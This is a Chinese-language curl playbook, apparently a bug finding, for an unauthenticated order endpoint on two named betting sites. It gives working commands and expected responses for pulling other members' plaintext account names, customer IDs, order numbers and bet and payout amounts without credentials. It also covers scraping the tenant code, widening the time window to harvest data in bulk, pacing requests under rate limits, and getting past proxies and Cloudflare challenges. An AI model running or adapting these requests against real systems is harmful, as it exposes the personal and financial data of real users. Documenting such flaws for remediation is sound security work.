# ============================================================
# TCG /lgw/v2/orders[/]/merchant/winning/recent 零凭据批量读中奖订单
# 性质：Jersey 按路径前缀鉴权模型的缺口 —— v2/merchant/winning 读资源未纳入鉴权前缀
# 影响：他人会员明文账号名 + customerId + 注单号 + 投注额/派奖额 + 投注内容/期号
# 实例：88tvb.win（479 条 / 187,386B / 7d，high）、s198.pw（3 条 / 1102B / 24h，medium）
# ============================================================

## 0. 取租户码（公开信息，不是凭据）
#    主站前端 bundle 里硬编码的 Merchant 头值
curl -sk --noproxy '*' -4 "https://<target>/" -o idx.html
grep -oE 'Merchant["'"'"']?\s*[:=]\s*["'"'"']?[A-Za-z0-9_]{4,20}' idx.html | sort -u | head
#    示例：Merchant: 88tvbhkdf1（88tvb.win）/ s198hkdf1（s198.pw）

## 1. 主判据 —— 零凭据读取
#    两个关键点：
#      a) 路径形态随实例不同（见下），单/双斜杠都要试
#      b) 整条请求不带 Authorization、不带 Cookie
T='https://<target>'
M='Merchant: <merchant>'
C=(--noproxy '*' -4 -k --path-as-is -m 30 -H "$M" -H 'Device: web' -H 'Language: zh-CN')

# 形态 A（88tvb.win）：单斜杠
curl -sS "${C[@]}" -D- \
  "$T/lgw/v2/orders/merchant/winning/recent?seconds_ago=604800" \
  -H 'Accept: */*' -H 'X-Gateway-Version: 1' -H "Referer: $T/"

# 形态 B（s198.pw）：双斜杠，前端原样，必须 --path-as-is
curl -sS "${C[@]}" -D- \
  "$T/lgw/v2/orders//merchant/winning/recent?seconds_ago=86400" \
  -H 'Accept: */*' -H 'X-Gateway-Version: 1' -H "Referer: $T/"

# 期望响应头：
#   HTTP/2 200
#   content-type: application/json
#   access-control-allow-origin: *（s198 实例）
#   无 x-error-code / 无 www-authenticate
# 期望响应体（JSON 数组，字段如下，值已脱敏）：
# [{"orderDetailId":<ORDER_DETAIL_ID>,
#   "orderContentId":<ORDER_CONTENT_ID>,
#   "customerId":<REDACTED>,          # 他人会员 ID
#   "customerName":"<REDACTED>",      # 他人会员账号名（明文）
#   "gameId":<GAME_ID>,
#   "gameCode":"TC11X5",
#   "gameName":"<GAME_NAME>",
#   "numero":"<DRAW_NUMBER>",         # 期号
#   "orderNum":"<REDACTED>",          # 注单号
#   "playId":<PLAY_ID>,
#   "playCode":"<PLAY_CODE>",
#   "bettingContent":"02-05-08,,,,,", # 投注内容
#   "bettingTime":<MS_TS>,
#   "betAmount":0.008,                # 下注额
#   "winAmount":0.1293,               # 派奖额
#   "winningNumber":"<NUMBERS>"}]

## 2. 基线（必做）：不带 seconds_ago
curl -sS "${C[@]}" -w '\n%{http_code} %{size_download}\n' \
  "$T/lgw/v2/orders/merchant/winning/recent"
# 实测：HTTP/2 200 / 2B / body 恰好 [] —— 路由存在但默认窗口无数据，可作后续差分基线

## 3. 时间窗活性对照（必做，排除静态页 / 统一伪造 200 / 缓存）
curl -sS "${C[@]}" -w '\n%{http_code} %{size_download}\n' \
  "$T/lgw/v2/orders/merchant/winning/recent?seconds_ago=1800"
# s198.pw 实测：200 / 2B / []（与 86400 的 1102B/3 条字节完全不同）
# 88tvb.win 实测：604800 → 200 / 187386B / 479 条；无参数 → 200 / 2B / []
# 结论：dataset 随 seconds_ago 变化 → 真实按时间窗查询的业务数据

## 4. 阴性对照 —— 同后端相邻订单资源必须仍受保护（决定结论成立与否）
curl -sS "${C[@]}" -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$T/lgw/orders/today"
# 实测：401 / content-length: 0 / 无 body / 无 x-error-code
# 结论：/lgw 并非全站裸奔 → 本条是 v2/merchant/winning 未纳入鉴权前缀的结构性缺口，
#       而不是「网关整体无鉴权」的假象

## 5. 租户码语义（88tvb.win 实测）
curl -sS --noproxy '*' -4 -k --path-as-is -m 30 -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$T/lgw/v2/orders/merchant/winning/recent?seconds_ago=604800" \
  -H 'Merchant: zzzznotexist999' -H 'Device: web' -H 'Language: CN'
# 实测：200 / 2B / []  —— 服务端只校验 Merchant 头「存在」，不校验商户有效性
# 推论：该头是租户路由不是凭据；但只有真实租户码才取得到数据，无效码拿空数组

## 6. 参数活性佐证（不要用它替代正常窗口对照）
curl -sS "${C[@]}" -w '\n%{http_code} %{size_download}\n' \
  "$T/lgw/v2/orders/merchant/winning/recent?seconds_ago=abc"
# 实测：HTTP/2 500 + 原生 java.lang.NumberFormatException（未包装异常原文）
# 意义：seconds_ago 确实进入服务端 handler 且异常未被统一包装

## 7. 放大
# seconds_ago 由客户端完全控制，逐级 3600 / 21600 / 86400 / 604800 串行拉取
# 触发限流则退避；s198 建议 ≥4.5s/req，88tvb 用 ≥1.5s/req 未见限流

## 判据汇总
# 命中（三条必须同时成立）：
#   ① 零 Authorization 下 200 + application/json + JSON 数组，且含
#      customerId / customerName / betAmount / winAmount / bettingContent 等他人资金字段
#   ② seconds_ago 变更 ⇒ body 变更（[] ↔ 非空）
#   ③ 同后端 /lgw/orders/today 同时刻仍 401 / 0B
# 证伪：
#   - 零凭据复测返回 401 / content-length: 0（像 /lgw/orders/today 那样）
#   - seconds_ago 变化后响应字节完全不变（静态假数据）
#   - 返回的 customerId 恒等于调用者会话身份（零会话场景下不可能）

## 常见失败原因（按踩坑频率排序）
# 1) curl 没加 --path-as-is：curl 会把路径里的 // 规范化成 / → 双斜杠实例 404。最常见的假阴性。
# 2) 斜杠形态用错：s198.pw 需双斜杠 //merchant，88tvb.win 单斜杠即命中 —— 两种都要试。
# 3) 漏 Merchant 头 → 租户路由不出去（该头是路由前提，不是凭据）。
# 4) 走了本机 HTTP 代理 → 200 被改写或超时；必须 --noproxy '*'
#    （python: requests.Session().trust_env=False，或 urllib ProxyHandler({})）。
# 5) 只用 IPv6 出口 → 加 -4 强制 IPv4。
# 6) 用浏览器直接打开 → 被 Cloudflare 挑战页污染，改用 curl 直连并带 Referer。
# 7) 用 seconds_ago 的响应体积当访问边界：88tvb 实测 0/1/60/3600 → 187780B，
#    86400/2592000/31536000/999999999/-1 → 31580B，该分档是缓存/分片行为，不是权限边界。

## 影响判定
# 泄露字段 = 他人会员可识别身份（customerName 明文）+ 真实资金语义（betAmount 下注额、
# winAmount 派奖额）+ 可定位凭证（orderNum、orderContentId、orderDetailId、numero、
# playCode、bettingContent 投注内容、winningNumber 开奖号）。
# 零凭据 + seconds_ago 可任意放大 ⇒ 低门槛批量他人注单数据出口。
# 88tvb.win 单次 479 条 / 187,386B、winAmount 合计 40673.25 ⇒ 按批量 PII 定 high；
# s198.pw 早期实例仅 3 条，定 medium。
# 未造成写操作、未造成资金变动，且不返回提现/银行/联系方式字段。